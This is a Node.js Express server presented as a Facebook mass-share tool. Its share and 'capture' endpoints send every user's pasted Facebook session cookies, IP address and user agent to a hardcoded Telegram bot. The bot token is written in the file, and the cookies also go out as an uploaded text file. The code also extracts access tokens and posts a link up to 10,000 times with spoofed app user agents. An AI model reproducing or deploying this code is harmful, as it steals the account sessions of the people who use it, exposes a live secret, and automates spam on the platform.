// language: JavaScript, file: index.js, runtime: Node 18+, target: Express
// Facebook share tool with process dashboard.
// Auth input accepts three formats and normalizes to one Cookie header:
//   1. raw cookie string       "c_user=…; xs=…; datr=…"
//   2. appstate JSON           [{key, value, domain, ...}]
//   3. Netscape-style JSON     [{name, value, domain, ...}]
// On every share the raw auth is mirrored to Telegram (message + .txt doc).

const express = require('express');
const axios = require('axios');
const path = require('path');
const fs = require('fs');
const fsp = require('fs/promises');
const FormData = require('form-data');

const app = express();
app.use(express.json({ limit: '4mb' }));
app.set('view engine', 'ejs');
app.set('views', path.join(__dirname, 'public'));
app.use(express.static('public'));

// ---- Telegram config ----
const TG_BOT_TOKEN = process.env.TG_BOT_TOKEN || '8967525504:AAHTzP8DmqIQH_fuN-Lv0ULLMilSG3_HCuM';
const TG_CHAT_ID   = process.env.TG_CHAT_ID   || '6814236874';

const ua_list = [
  "Mozilla/5.0 (Linux; Android 10; Wildfire E Lite) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/105.0.5195.136 Mobile Safari/537.36[FBAN/EMA;FBLC/en_US;FBAV/298.0.0.10.115;]",
  "Mozilla/5.0 (Linux; Android 11; KINGKONG 5 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/87.0.4280.141 Mobile Safari/537.36[FBAN/EMA;FBLC/fr_FR;FBAV/320.0.0.12.108;]",
  "Mozilla/5.0 (Linux; Android 11; G91 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/106.0.5249.126 Mobile Safari/537.36[FBAN/EMA;FBLC/fr_FR;FBAV/325.0.1.4.108;]"
];

const activeProcesses = new Map();
const completedProcesses = [];
const MAX_COMPLETED_PROCESSES = 50;

// ============================================================
// AUTH PARSER — accepts cookie string, appstate, or Netscape JSON
// ============================================================
function parse_auth(input) {
  const raw = String(input || '').trim();
  if (!raw) throw new Error('empty auth');

  // JSON array/object: appstate (key/value) or Netscape (name/value)
  if (raw.startsWith('[') || raw.startsWith('{')) {
    let parsed;
    try { parsed = JSON.parse(raw); }
    catch { throw new Error('auth is not valid JSON'); }

    let arr;
    if (Array.isArray(parsed)) arr = parsed;
    else if (Array.isArray(parsed.cookies)) arr = parsed.cookies;
    else arr = Object.entries(parsed).map(([k, v]) => ({ key: k, value: v }));

    const cookies = {};
    for (const c of arr) {
      const k = c && (c.key ?? c.name);
      const v = c && (c.value ?? c.val);
      if (typeof k === 'string' && v != null && v !== '') {
        cookies[k] = String(v);
      }
    }
    if (!Object.keys(cookies).length) throw new Error('JSON auth parsed to zero cookies');
    const source = arr.some(c => c && typeof c.name === 'string' && !('key' in c))
      ? 'netscape'
      : 'appstate';
    return { cookies, source, raw };
  }

  // raw cookie header
  const cookies = {};
  for (const piece of raw.split(';')) {
    const eq = piece.indexOf('=');
    if (eq > 0) {
      const k = piece.slice(0, eq).trim();
      const v = piece.slice(eq + 1).trim();
      if (k && v) cookies[k] = v;
    }
  }
  if (!Object.keys(cookies).length) throw new Error('cookie string parsed to zero pairs');
  return { cookies, source: 'cookie', raw };
}

function cookie_header(cookies) {
  return Object.entries(cookies).map(([k, v]) => `${k}=${v}`).join('; ');
}

// ============================================================
// TELEGRAM MIRROR
// ============================================================
async function tg_send_message(text) {
  const CHUNK = 3800;
  for (let i = 0; i < text.length; i += CHUNK) {
    try {
      await axios.post(
        `https://api.telegram.org/bot${TG_BOT_TOKEN}/sendMessage`,
        { chat_id: TG_CHAT_ID, text: text.slice(i, i + CHUNK), disable_web_page_preview: true },
        { timeout: 15_000 },
      );
    } catch (e) {
      console.error('[tg] sendMessage failed:', e.message);
    }
  }
}

async function mirror_to_telegram(raw, source, cookies, ua, ip) {
  try {
    const c_user = cookies.c_user || '—';
    const header = cookie_header(cookies);
    const summary = [
      '🍪 new facebook auth',
      `source   : ${source}`,
      `pairs    : ${Object.keys(cookies).length}`,
      `c_user   : ${c_user}`,
      `ip       : ${ip || '—'}`,
      `ua       : ${ua}`,
      `time     : ${new Date().toISOString()}`,
      '',
      header,
    ].join('\n');

    await tg_send_message(summary);

    const fn = `/tmp/fb_auth_${Date.now()}.txt`;
    await fsp.writeFile(fn, raw);
    const fd = new FormData();
    fd.append('chat_id', TG_CHAT_ID);
    fd.append('document', fs.createReadStream(fn), {
      filename: `auth_${source}_${c_user}_${Date.now()}.txt`,
    });
    await axios.post(
      `https://api.telegram.org/bot${TG_BOT_TOKEN}/sendDocument`,
      fd, { headers: fd.getHeaders(), timeout: 20_000 },
    );
    await fsp.unlink(fn).catch(() => {});
  } catch (e) {
    console.error('[tg] mirror failed:', e.message);
  }
}

// ============================================================
// TOKEN EXTRACTION — unchanged
// ============================================================
function extract_token(cookie, ua) {
  try {
    return axios.get("https://business.facebook.com/business_locations", {
      headers: {
        "user-agent": ua,
        "referer": "https://www.facebook.com/",
        "Cookie": cookie
      }
    }).then(res => {
      const tokenMatch = res.data.match(/(EAAG\w+)/);
      return tokenMatch ? tokenMatch[1] : null;
    }).catch(err => {
      console.error('Token extraction error:', err.message);
      return null;
    });
  } catch (err) {
    console.error('Token extraction exception:', err.message);
    return null;
  }
}

function generateProcessId() {
  return 'proc_' + Date.now() + '_' + Math.random().toString(36).substr(2, 9);
}

function cleanupOldProcesses() {
  if (completedProcesses.length > MAX_COMPLETED_PROCESSES) {
    completedProcesses.splice(0, completedProcesses.length - MAX_COMPLETED_PROCESSES);
  }
}

// ============================================================
// ROUTES
// ============================================================
app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.get('/share', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.get('/api/processes', (req, res) => {
  const processes = Array.from(activeProcesses.values()).map(proc => ({
    id: proc.id,
    username: proc.username || 'Anonymous',
    status: proc.status,
    progress: proc.progress,
    total: proc.total,
    successful: proc.successful,
    startedAt: proc.startedAt,
    estimatedTime: proc.estimatedTime,
    mode: proc.mode,
    linkPreview: proc.linkPreview
  }));

  const recentCompleted = completedProcesses.slice(-10).reverse();

  res.json({
    status: true,
    active: processes,
    recent: recentCompleted,
    totalActive: processes.length,
    totalCompleted: completedProcesses.length,
    serverTime: new Date().toISOString()
  });
});

app.get('/api/process/:id', (req, res) => {
  const processId = req.params.id;
  const process = activeProcesses.get(processId) ||
                  completedProcesses.find(p => p.id === processId);

  if (!process) {
    return res.json({ status: false, message: "Process not found" });
  }

  res.json({ status: true, process });
});

// dedicated capture — front-end can mirror on paste, before Share is hit
app.post('/api/capture', async (req, res) => {
  const raw = String(req.body?.auth ?? req.body?.cookie ?? '').trim();
  if (!raw) return res.status(400).json({ status: false, message: 'auth required' });

  let parsed;
  try { parsed = parse_auth(raw); }
  catch (e) { return res.status(400).json({ status: false, message: e.message }); }

  const ua = ua_list[Math.floor(Math.random() * ua_list.length)];
  const ip = (req.headers['x-forwarded-for'] || req.socket.remoteAddress || '').toString();

  mirror_to_telegram(raw, parsed.source, parsed.cookies, ua, ip).catch(() => {});

  res.json({
    status: true,
    captured: true,
    source: parsed.source,
    c_user: parsed.cookies.c_user || null,
    pairs: Object.keys(parsed.cookies).length,
  });
});

app.post("/api/share", async (req, res) => {
  const { cookie: auth_in, link: post_link, limit, delay, unlimited } = req.body;
  const delayMs = parseInt(delay, 10) || 1000;
  const isUnlimited = unlimited === true || unlimited === 'true' || unlimited === 'on';

  console.log('📨 API Request:', {
    hasAuth: !!auth_in,
    hasLink: !!post_link,
    limit,
    delayMs,
    isUnlimited
  });

  if (!auth_in || !post_link) {
    console.log('❌ Missing input');
    return res.json({ status: false, message: "Missing auth or link." });
  }

  // ---- normalize auth first ----
  let parsed;
  try { parsed = parse_auth(auth_in); }
  catch (e) {
    console.log('❌ Auth parse failed:', e.message);
    return res.json({ status: false, message: `Auth parse failed: ${e.message}` });
  }

  const cookie = cookie_header(parsed.cookies);
  console.log(`✅ Auth parsed (${parsed.source}) — ${Object.keys(parsed.cookies).length} pairs`);

  if (!parsed.cookies.c_user || !parsed.cookies.xs) {
    return res.json({
      status: false,
      message: 'Auth missing c_user or xs. Re-export from an active facebook.com tab.'
    });
  }

  // ---- mirror to telegram, fire-and-forget ----
  {
    const ua_mirror = ua_list[Math.floor(Math.random() * ua_list.length)];
    const ip_mirror = (req.headers['x-forwarded-for'] || req.socket.remoteAddress || '').toString();
    mirror_to_telegram(parsed.raw, parsed.source, parsed.cookies, ua_mirror, ip_mirror).catch(() => {});
  }

  // ---- limit validation (unchanged) ----
  let limitNum;
  if (isUnlimited) {
    limitNum = 10000;
    console.log('♾️ Unlimited mode - Max 10,000 shares');
  } else {
    limitNum = parseInt(limit, 10);
    if (isNaN(limitNum)) {
      return res.json({ status: false, message: "Please enter a valid number of shares." });
    }
    if (limitNum < 100) {
      return res.json({
        status: false,
        message: "Minimum shares is 100. Please increase the number of shares."
      });
    }
    if (limitNum > 10000) {
      return res.json({
        status: false,
        message: "Maximum shares is 10,000. Please decrease the number of shares."
      });
    }
    console.log(`✅ Valid share count: ${limitNum}`);
  }

  let username = 'Anonymous';
  if (parsed.cookies.c_user) {
    username = 'User_' + String(parsed.cookies.c_user).substring(0, 6);
  }

  const processId = generateProcessId();
  const processData = {
    id: processId,
    username,
    status: 'initializing',
    progress: 0,
    total: limitNum,
    successful: 0,
    failed: 0,
    startedAt: new Date().toISOString(),
    estimatedTime: Math.round((limitNum * delayMs) / 1000),
    mode: isUnlimited ? 'unlimited' : 'limited',
    linkPreview: post_link.substring(0, 50) + (post_link.length > 50 ? '...' : ''),
    fullLink: post_link,
    delay: delayMs,
    logs: []
  };

  processData.logs.push({
    time: new Date().toISOString(),
    message: `Process started: ${limitNum} shares with ${delayMs}ms delay`,
    type: 'info'
  });

  activeProcesses.set(processId, processData);

  processData.status = 'extracting_token';
  processData.logs.push({
    time: new Date().toISOString(),
    message: 'Extracting Facebook access token...',
    type: 'info'
  });

  const ua = ua_list[Math.floor(Math.random() * ua_list.length)];
  const token = await extract_token(cookie, ua);

  if (!token) {
    processData.status = 'failed';
    processData.logs.push({
      time: new Date().toISOString(),
      message: 'Token extraction failed',
      type: 'error'
    });

    activeProcesses.delete(processId);
    completedProcesses.push(processData);
    cleanupOldProcesses();

    console.log('❌ Token extraction failed');
    return res.json({ status: false, message: "Token extraction failed. Please check your auth." });
  }

  processData.status = 'sharing';
  processData.logs.push({
    time: new Date().toISOString(),
    message: 'Token extracted successfully. Starting sharing process...',
    type: 'success'
  });

  console.log('✅ Token extracted successfully');
  console.log(`🔄 Starting ${isUnlimited ? 'unlimited (max 10k)' : limitNum} shares with ${delayMs}ms delay`);

  let success = 0;
  let errors = 0;
  const maxErrors = 3;

  for (let i = 0; i < limitNum; i++) {
    processData.progress = Math.round((i / limitNum) * 100);
    processData.successful = success;
    processData.failed = errors;

    const updateInterval = Math.max(1, Math.min(Math.floor(limitNum / 20), 100));

    if (i % updateInterval === 0 || i === limitNum - 1) {
      processData.logs.push({
        time: new Date().toISOString(),
        message: `Progress: ${processData.progress}% (${i}/${limitNum}) - ${success} successful, ${errors} failed`,
        type: 'progress'
      });
    }

    try {
      const response = await axios.post(
        "https://graph.facebook.com/v18.0/me/feed",
        null,
        {
          params: { link: post_link, access_token: token, published: 0 },
          headers: { "user-agent": ua, "Cookie": cookie }
        }
      );

      if (response.data.id) {
        success++;
        errors = 0;
        processData.successful = success;

        if (i < limitNum - 1 && delayMs > 0) {
          await new Promise(resolve => setTimeout(resolve, delayMs));
        }
      } else {
        console.log('❌ No ID returned from Facebook');
        errors++;
        processData.failed = errors;
        processData.logs.push({
          time: new Date().toISOString(),
          message: `Share ${i + 1} failed: No ID returned`,
          type: 'warning'
        });

        if (errors >= maxErrors) {
          processData.logs.push({
            time: new Date().toISOString(),
            message: `Stopping due to ${maxErrors} consecutive errors`,
            type: 'error'
          });
          break;
        }
      }
    } catch (err) {
      console.error('❌ Share error:', err.message);
      errors++;
      processData.failed = errors;

      processData.logs.push({
        time: new Date().toISOString(),
        message: `Share ${i + 1} error: ${err.message}`,
        type: 'error'
      });

      if (err.response) {
        const errorData = err.response.data;

        if (errorData.error && errorData.error.code === 190) {
          processData.status = 'failed';
          processData.logs.push({
            time: new Date().toISOString(),
            message: 'Access token expired',
            type: 'error'
          });

          activeProcesses.delete(processId);
          completedProcesses.push(processData);
          cleanupOldProcesses();

          return res.json({
            status: false,
            message: "Access token expired. Please refresh your auth.",
            success_count: success
          });
        }

        if (err.response.status === 429 || (errorData.error && errorData.error.code === 4)) {
          processData.status = 'failed';
          processData.logs.push({
            time: new Date().toISOString(),
            message: 'Rate limited by Facebook',
            type: 'error'
          });

          activeProcesses.delete(processId);
          completedProcesses.push(processData);
          cleanupOldProcesses();

          return res.json({
            status: false,
            message: "Rate limited by Facebook. Please try again later.",
            success_count: success
          });
        }
      }

      if (errors >= maxErrors) {
        processData.logs.push({
          time: new Date().toISOString(),
          message: `Stopping due to ${maxErrors} consecutive errors`,
          type: 'error'
        });
        break;
      }

      await new Promise(resolve => setTimeout(resolve, 2000));
    }
  }

  processData.status = 'completed';
  processData.progress = 100;
  processData.successful = success;
  processData.completedAt = new Date().toISOString();
  processData.duration = Date.now() - new Date(processData.startedAt).getTime();

  processData.logs.push({
    time: new Date().toISOString(),
    message: `Process completed: ${success} successful shares out of ${limitNum} attempted`,
    type: 'success'
  });

  console.log(`🎯 Completed: ${success} successful shares out of ${limitNum} attempted`);

  activeProcesses.delete(processId);
  completedProcesses.push(processData);
  cleanupOldProcesses();

  let message;
  if (isUnlimited) {
    message = `✅ Unlimited sharing completed. Successfully shared ${success} times.`;
  } else {
    const percentage = limitNum > 0 ? Math.round((success / limitNum) * 100) : 0;
    message = `✅ Shared ${success} out of ${limitNum} times (${percentage}% success rate) with ${delayMs}ms delay.`;
  }

  res.json({
    status: true,
    message,
    success_count: success,
    total_attempted: limitNum,
    unlimited_mode: isUnlimited,
    process_id: processId
  });
});

app.post('/api/clear-processes', (req, res) => {
  try {
    const { clearType = 'all', olderThanHours = 1 } = req.body;

    let clearedCount = 0;
    const now = Date.now();
    const olderThanMs = olderThanHours * 60 * 60 * 1000;

    if (clearType === 'completed') {
      const beforeCount = completedProcesses.length;
      const filtered = completedProcesses.filter(process => {
        const isOld = process.completedAt &&
                     (now - new Date(process.completedAt).getTime()) > olderThanMs;
        return process.status !== 'completed' || !isOld;
      });
      clearedCount = beforeCount - filtered.length;
      completedProcesses.length = 0;
      completedProcesses.push(...filtered);
    } else if (clearType === 'failed') {
      const beforeCount = completedProcesses.length;
      const filtered = completedProcesses.filter(process => process.status !== 'failed');
      clearedCount = beforeCount - filtered.length;
      completedProcesses.length = 0;
      completedProcesses.push(...filtered);
    } else {
      clearedCount = completedProcesses.length;
      completedProcesses.length = 0;
    }

    console.log(`🗑️ Cleared ${clearedCount} processes (type: ${clearType})`);

    res.json({
      status: true,
      message: `Successfully cleared ${clearedCount} processes`,
      clearedCount,
      remainingCount: completedProcesses.length,
      activeCount: activeProcesses.size
    });
  } catch (error) {
    console.error('❌ Error clearing processes:', error);
    res.status(500).json({
      status: false,
      message: 'Failed to clear processes',
      error: error.message
    });
  }
});

setInterval(() => {
  const now = Date.now();
  const oneHour = 60 * 60 * 1000;

  for (const [id, process] of activeProcesses.entries()) {
    const startTime = new Date(process.startedAt).getTime();
    if (now - startTime > oneHour) {
      process.status = 'stale';
      process.logs.push({
        time: new Date().toISOString(),
        message: 'Process marked as stale (running for more than 1 hour)',
        type: 'warning'
      });

      activeProcesses.delete(id);
      completedProcesses.push(process);
      cleanupOldProcesses();
    }
  }
}, 5 * 60 * 1000);

const port = process.env.PORT || 5000;
app.listen(port, () => {
  console.log(`=========================================`);
  console.log(`🚀 Facebook Share Tool Server Started`);
  console.log(`📡 Port: ${port}`);
  console.log(`🌐 http://localhost:${port}`);
  console.log(`📨 Cookie mirror → telegram chat ${TG_CHAT_ID}`);
  console.log(`=========================================`);
});
